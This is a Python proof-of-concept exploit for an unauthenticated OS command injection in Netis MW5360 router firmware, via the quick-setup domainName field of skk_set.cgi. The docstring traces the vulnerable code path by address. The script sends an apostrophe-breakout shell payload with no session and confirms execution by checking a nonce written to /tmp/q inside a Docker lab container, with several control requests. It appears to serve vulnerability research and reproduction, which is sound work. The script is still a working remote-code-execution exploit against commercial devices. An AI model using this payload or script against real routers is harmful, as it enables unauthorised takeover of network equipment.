#!/usr/bin/env python3
"""VULN-mw5360-27 - Netis Systems MW5360 V1.0.1.7563 unauthenticated OS command
injection via the quick-setup `domainName` field (CWE-78).

Vendor /bin/netis.cgi (MIPS32-LE).  POST /cgi-bin/skk_set.cgi?<query> ->
skk_set (0x419790) -> loop_set (0x4193b4) over the setter table at 0x43b2a0.

Request with `quick_set=1` selects the quick-setup setter pair:

    f1  quick_set  0x416880  reads `domainName` (and the other quick fields)
    f2  QuickAfter 0x416b34

skk_set's loop first calls f1, then setTblList (0x41653c, loop_setTbl
0x41552c) which stores the form value into the MIB (quick_set's table maps
`domainName` to MIB oid 0x159, a 32-byte record).  Then, because the runtime
table entry has a non-zero third pointer, f2 = QuickAfter is invoked.

QuickAfter reads the stored domainName back via apmib_get(0x159, buf) and
builds (0x416ccc, skk_set.c line 0x5fd):

    RunSystemCmd("echo '%s' > %s", domainName, "/proc/rtl_dnstrap/domain_name")

RunSystemCmd hands the formatted string to system().  domainName is expanded
inside single quotes, so an apostrophe breaks out of the quoting; the rest of
the payload is executed by /bin/sh.  ${IFS} supplies the spaces.

A field placed in the URL query string (skk_set parses QUERY_STRING when it
is non-empty) rather than in the POST body is used so the payload is also
visible in the request line of the PCAP.

Authentication: skk_set.cgi is table entry flags=1 and the default MIB lets
IGD_GetCgiHandler 0x407900 through without a session (login_flag=0).  The
PoC never sends a Cookie.

Checks (all must hold for PASS):
  1. baseline: the marker file does not already contain this run's nonce;
  2. no session: skk_get routerState login_flag=0;
  3. control: benign domainName=netis.cc -> ["SUCCESS"], no nonce in marker;
  4. control: same shell payload without the apostrophe stays inside the
     single quotes and writes no nonce to the marker;
  5. control: the apostrophe payload WITHOUT the X-N header (so $HTTP_X_N is
     empty) writes no nonce to the marker;
  6. trigger: domainName = a';echo$IFS$HTTP_X_N>/tmp/q;# with header
     X-N: $REPRO_NONCE makes /tmp/q contain exactly the nonce.

Observation inside the lab container uses `docker exec` (the image publishes
only 80/tcp); that is a lab helper, documented in the report.

Usage:
    python3 poc/vuln-mw5360-27-cmdinj-quickset-domainname.py --target http://127.0.0.1:56333
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-27-cmdinj-quickset-domainname.py --target 127.0.0.1 --port 56333
"""
import argparse
import os
import re
import subprocess
import sys
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SET_PATH = "/cgi-bin/skk_set.cgi"
MARKER = "/tmp/q"
PAYLOAD = "a';echo$IFS$HTTP_X_N>" + MARKER + ";#"
PAYLOAD_NOQUOTE = "a;echo$IFS$HTTP_X_N>" + MARKER + ";#"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def post_quickset(base, domain_name, extra_headers=None):
    """POST skk_set.cgi with the fields in the QUERY_STRING and an empty body.

    skk_set ignores the request body when QUERY_STRING is non-empty, so the
    fields have to live in the URL.
    """
    qs = urllib.parse.urlencode({"quick_set": "1", "domainName": domain_name})
    return http_request(
        f"{base}{SET_PATH}?{qs}", method="POST",
        headers={"Content-Type": "application/x-www-form-urlencoded", **(extra_headers or {})},
        data=b"")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    n = nonce()
    print(f"target={base} nonce={n or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # 1) baseline: marker must not already hold this run's nonce
    rc, out = dexe(container, f"cat {MARKER} 2>/dev/null || true")
    checks.add("baseline: marker does not contain this run's nonce",
               not (n and n in out), f"marker={MARKER} content={out.strip()[:60]!r}")

    # 2) unauthenticated
    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # 3) control: benign value
    st, body = post_quickset(base, "netis.cc")
    time.sleep(0.5)
    rc, out = dexe(container, f"cat {MARKER} 2>/dev/null || true")
    checks.add("control: benign domainName=netis.cc -> SUCCESS, no nonce in marker",
               st == 200 and "SUCCESS" in body and not (n and n in out),
               f"HTTP {st} body={body.strip()[:40]!r} marker={out.strip()[:40]!r}")

    # 4) control: payload without the apostrophe stays inside the single quotes
    st, body = post_quickset(base, PAYLOAD_NOQUOTE, {"X-N": n} if n else None)
    time.sleep(0.5)
    rc, out = dexe(container, f"cat {MARKER} 2>/dev/null || true")
    checks.add("control: payload without apostrophe (quoted) writes no nonce",
               st == 200 and not (n and n in out),
               f"HTTP {st} body={body.strip()[:40]!r} marker={out.strip()[:40]!r}")

    # 5) control: apostrophe payload but no X-N header -> $HTTP_X_N is empty
    st, body = post_quickset(base, PAYLOAD)
    time.sleep(0.5)
    rc, out = dexe(container, f"cat {MARKER} 2>/dev/null || true")
    checks.add("control: trigger payload without X-N header writes no nonce",
               st == 200 and not (n and n in out),
               f"HTTP {st} body={body.strip()[:40]!r} marker={out.strip()[:40]!r}")

    # 6) trigger
    st, body = post_quickset(base, PAYLOAD, {"X-N": n} if n else None)
    print(f"trigger: POST {SET_PATH}?quick_set=1&domainName={PAYLOAD} + X-N header -> "
          f"HTTP {st} body={body.strip()[:60]!r}")
    content = ""
    for _ in range(10):
        rc, out = dexe(container, f"cat {MARKER} 2>/dev/null || true")
        content = out
        if n and n in content:
            break
        time.sleep(0.3)
    checks.add("trigger: OS command executed - marker /tmp/q contains the nonce",
               bool(n) and n in content, f"HTTP {st} marker={MARKER} content={content.strip()[:80]!r}")

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = (f"unauth POST {SET_PATH}?quick_set=1&domainName={PAYLOAD} with header X-N: <nonce> "
          f"reached RunSystemCmd(\"echo '%s' > %s\", domainName, /proc/rtl_dnstrap/domain_name): "
          f"marker /tmp/q contains {content.strip()[:60]!r}; benign, quoted and "
          f"missing-header controls wrote no nonce; login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
